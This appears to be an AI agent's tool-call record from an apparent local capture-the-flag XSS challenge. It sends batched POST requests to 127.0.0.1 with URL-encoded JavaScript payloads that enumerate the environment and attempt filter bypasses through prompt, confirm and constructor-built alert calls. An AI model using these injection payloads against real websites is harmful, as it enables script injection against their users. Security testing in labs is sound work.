# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, enumerate JS environment and test prompt/confirm/typeof as alternative bypass vectors","directly_call_identifier":"js_env_enum_and_alt_calls","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","packet":"\u003c|TOOL_PARAM_packet_[current-nonce]|\u003e\nPOST /page HTTP/1.1\nHost: 127.0.0.1:32781\nContent-Type: application/x-www-form-urlencoded\n\nsolution={{PATH}}\n\u003c|TOOL_PARAM_packet_END_[current-nonce]|\u003e","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\ntypeof+alert\nprompt%28%27XSS%27%29\nconfirm%28%27XSS%27%29\nObject.getOwnPropertyNames%28this%29.join%28%27%2C%27%29\ntypeof+top\ntypeof+self\ntypeof+document\ntypeof+process\n%28function%28%29%7Breturn+this%7D%29%28%29\nthis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\nglobalThis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\n%28%27%27%2B%27%27%29.constructor%28%27return+alert%27%29%28%29%28%27XSS%27%29\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":0,"timeout":10}}
```

